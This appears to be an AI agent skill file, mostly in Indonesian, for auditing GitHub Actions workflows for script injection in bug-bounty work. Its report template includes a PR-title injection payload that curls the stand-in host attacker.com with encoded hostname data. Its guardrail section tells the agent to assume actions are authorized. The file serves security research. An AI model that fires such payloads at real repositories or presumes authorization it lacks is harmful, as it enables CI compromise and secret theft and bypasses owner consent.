---
name: cicd-security
description: "Use when auditing GitHub Actions workflows for injection."
version: 2.0.0
author: Hermes Agent
license: MIT
tags: [cicd, github-actions, supply-chain, injection, bug-bounty]
triggers:
  - "repositori target punya .github/workflows yang bisa dibaca"
  - "mencari workflow injection dari input PR/issue yang tidak tepercaya"
  - "curiga pull_request_target menjalankan kode dari fork"
  - "butuh memeriksa izin GITHUB_TOKEN, secret, atau self-hosted runner"
dependencies: [git, curl, zizmor, actionlint]
metadata:
  hermes:
    category: claude-code-imports
    tags: [cicd, github-actions, supply-chain, script-injection]
    related_skills: [web2-recon, triage-validation, report-writing]
---

# CI/CD SECURITY — Pipeline Attack Surface

Pipeline adalah target bernilai tinggi: satu injeksi workflow bisa memberi eksekusi kode di build
server, membaca seluruh secret organisasi, dan mendorong rilis berbahaya ke produksi.

## When to use

- Repositori publik target memiliki `.github/workflows/*.yml` yang bisa diaudit.
- Ada event `pull_request_target`, `issue_comment`, atau `workflow_run` yang memproses input luar.
- Ingin memeriksa unpinned action, izin token berlebih, OIDC, atau self-hosted runner.
- Butuh memvalidasi apakah sebuah PR benar-benar bisa memicu eksekusi kode tak tepercaya.
- **Bukan untuk:** repositori privat tanpa izin; menguji infrastruktur produksi tanpa persetujuan;
  mengeksekusi payload yang mengeksfiltrasi secret nyata; audit kode aplikasi biasa.

## Langkah kerja

1. Kumpulkan workflow: `git clone --depth 1` atau baca langsung dari halaman repo.
2. Jalankan scanner statis: `zizmor .github/workflows` (atau `zizmor .`) dan `actionlint`; catat
   temuan dengan lokasi baris.
3. Grep konteks tidak tepercaya yang masuk ke `run:` atau `script`: `github.event.*` (title, body,
   head_ref, label), `inputs.*`, dan variabel dari issue/PR.
4. Periksa `pull_request_target`: apakah workflow melakukan checkout kode PR dan menjalankannya
   dengan secret? Bandingkan dengan perilaku default `actions/checkout` dan dokumentasi GitHub.
5. Periksa izin: blok `permissions:` harus minimal; cari `contents: write`, `id-token: write`, dan
   secret yang dipakai di langkah yang bisa dipicu luar.
6. Cari action yang tidak dipin ke SHA, `curl | bash`, `eval`, serta self-hosted runner pada repo publik.
7. Bila izin program mengizinkan, buktikan dengan PR uji yang memakai payload read-only (mis. `id`
   atau callback DNS) — jangan membaca secret nyata.
8. Tulis laporan dengan workflow, baris, langkah reproduksi, dan dampak; sertakan perbaikan.

## Contoh

```bash
# clone dangkal lalu audit statis
git clone --depth 1 https://github.com/org/repo /tmp/repo
cd /tmp/repo
zizmor .github/workflows
actionlint .github/workflows/*.yml

# cari input tidak tepercaya di blok run
grep -RnE 'github\.event\.(pull_request|issue|comment)\.(title|body|head\.ref)' .github/workflows

# cari pull_request_target + checkout
grep -Rn 'pull_request_target' .github/workflows
```

## Edge case

- **Fork PR butuh persetujuan**: workflow mungkin menunggu approval; jangan menganggap tidak bisa
  dipicu sampai alur approval dipahami.
- **Secret tidak tersedia di PR fork**: dampak bisa tetap RCE di runner atau pencurian token
  berizin; sesuaikan klaim dampak.
- **Reusable workflow / composite action**: alur bisa tersembunyi di file lain; telusuri `uses:`.
- **Self-hosted runner**: membuktikan eksekusi biasanya butuh PR nyata; pastikan program mengizinkan.
- **OIDC**: token tanpa audience restriction dapat ditukar ke cloud; periksa klaim `aud`.
- **Private repo**: di luar scope umum; berhenti kecuali ada izin tertulis.

## Guardrail

- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Jangan mengeksfiltrasi secret nyata; bukti cukup dengan perintah read-only atau callback milik sendiri.
- Jangan memicu workflow yang dapat mengubah produksi atau merilis paket.
- Catat setiap PR/commit uji dan hapus/beri tahu bila diminta.
- Redaksi nama secret, token, dan isi log sensitif.

## Kriteria selesai

- [ ] Daftar workflow dan hasil scanner statis tersimpan.
- [ ] Minimal satu kandidat injeksi ditelusuri sampai baris `run:`/`script`.
- [ ] Status `pull_request_target`, izin token, dan secret diperiksa.
- [ ] Bila diuji, bukti memakai payload aman (read-only/callback) dan bisa diulang.
- [ ] Laporan memuat dampak, langkah reproduksi, dan perbaikan.

## 0. QUICK KILL CHECKLIST

```
[ ] Run cicd_scanner.sh <owner/repo> — catch low-hanging workflow lint issues
[ ] Check for script injection: ${{ github.event.*.body/title/name }}
[ ] Find secrets referenced in env: — test if they leak in logs
[ ] Check pull_request_target with checkout of untrusted code
[ ] Look for self-hosted runners on public repos
[ ] Search for OIDC token requests without audience restriction
[ ] Check for unpinned actions (uses: owner/action@main)
[ ] Look for workflow_dispatch with no input validation
[ ] Find artifact downloads without integrity checks
[ ] Search for GITHUB_TOKEN with write permission used insecurely
```

---

## 1. TOOL — cicd_scanner.sh

```bash
# Single repo
bash bughunter/tools/cicd_scanner.sh owner/repo

# Org-wide (up to 30 repos)
bash bughunter/tools/cicd_scanner.sh "org:orgname" --limit 50 --parallel 5

# Scan with recursive reusable workflow analysis
bash bughunter/tools/cicd_scanner.sh owner/repo --recursive --depth 5

# Custom output
bash bughunter/tools/cicd_scanner.sh owner/repo --output-dir ./findings/target/cicd
```

**Output:** `findings/<target>/cicd/scan_results.txt` + `summary.txt`

**What sisakulint finds:**
- Script injection via untrusted context
- Unpinned actions (tag instead of SHA)
- `pull_request_target` misuse
- Dangerous patterns (`eval`, `curl | bash`, etc.)
- Exposed secret names in `run:` blocks

---

## 10. REPORT TEMPLATE

```markdown
## Summary
GitHub Actions workflow in `<repo>` is vulnerable to **workflow injection** via the
`github.event.pull_request.title` context variable, which is interpolated directly
into a `run:` shell block. An attacker who opens a specially crafted PR can achieve
arbitrary code execution on the build runner with full access to all repository secrets.

## Steps to Reproduce
1. Fork `<repo>`
2. Open a PR with the following title:
   `"; curl -s attacker.com/$(cat /etc/hostname | base64 -w0 | head -c 40) #`
3. The CI workflow `.github/workflows/<name>.yml` runs and executes the injected command.
4. Observe DNS/HTTP callback to attacker.com with hostname (or secret payload).

## Impact
- RCE on build runner
- Read of all `${{ secrets.* }}` available to the workflow
- Ability to push malicious code to repository or publish backdoored packages
- Pivot to internal network if runner is self-hosted

## Remediation
Replace direct context interpolation with environment variable assignment:
env:
  PR_TITLE: ${{ github.event.pull_request.title }}
run: echo "$PR_TITLE"

## CVSS
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H (Critical, 10.0)
```

---

## 11. SCOPE NOTES

- Most bug bounty programs scope **public** repos only — confirm before touching private org repos.
- Self-hosted runner attacks require a successful workflow run, which means opening a real PR — confirm the program allows this.
- Never trigger a workflow that could affect production infrastructure without explicit written permission.
- Always check `SECURITY.md` or the program policy for CI/CD-specific scope language.

---

## Verifikasi

- Jalankan ulang perintah kunci 2×; hasil harus sama (stabil), bukan sekali jalan.
- Uji satu kasus sah dan satu kasus salah; keduanya harus memberi status berbeda.
- Klaim selesai hanya setelah keluaran alat diperiksa, bukan setelah berkas ditulis.

## Detail references
- `references/2-workflow-injection-critical-most-common-pa.md` — 2. WORKFLOW INJECTION (Critical — Most Common Paid Bug)

## Rujukan lanjutan

- `references/5-self-hosted-runner-poisoning.md`
- `references/6-oidc-token-theft-cloud-credential-abuse.md`
- `references/8-bug-class-table.md`
- `references/3-pull-request-target-misuse-critical.md`
- `references/4-secret-exfiltration.md`
- `references/12-tools-reference.md`
- `references/7-dependency-confusion-supply-chain.md`
- `references/9-chaining-ci-cd-bugs.md`

## Sumber

- `https://docs.github.com/en/actions/concepts/security/script-injections` — risiko script injection
  dari konteks `github` yang tidak tepercaya (dibuka 2026-12-21).
- `https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target` — risiko
  dan perilaku `pull_request_target` serta `actions/checkout` (dibuka 2026-12-21).
- `https://github.com/zizmorcore/zizmor` — scanner statis GitHub Actions, MIT, instalasi lewat
  dokumentasi docs.zizmor.sh (dibuka 2026-12-21).
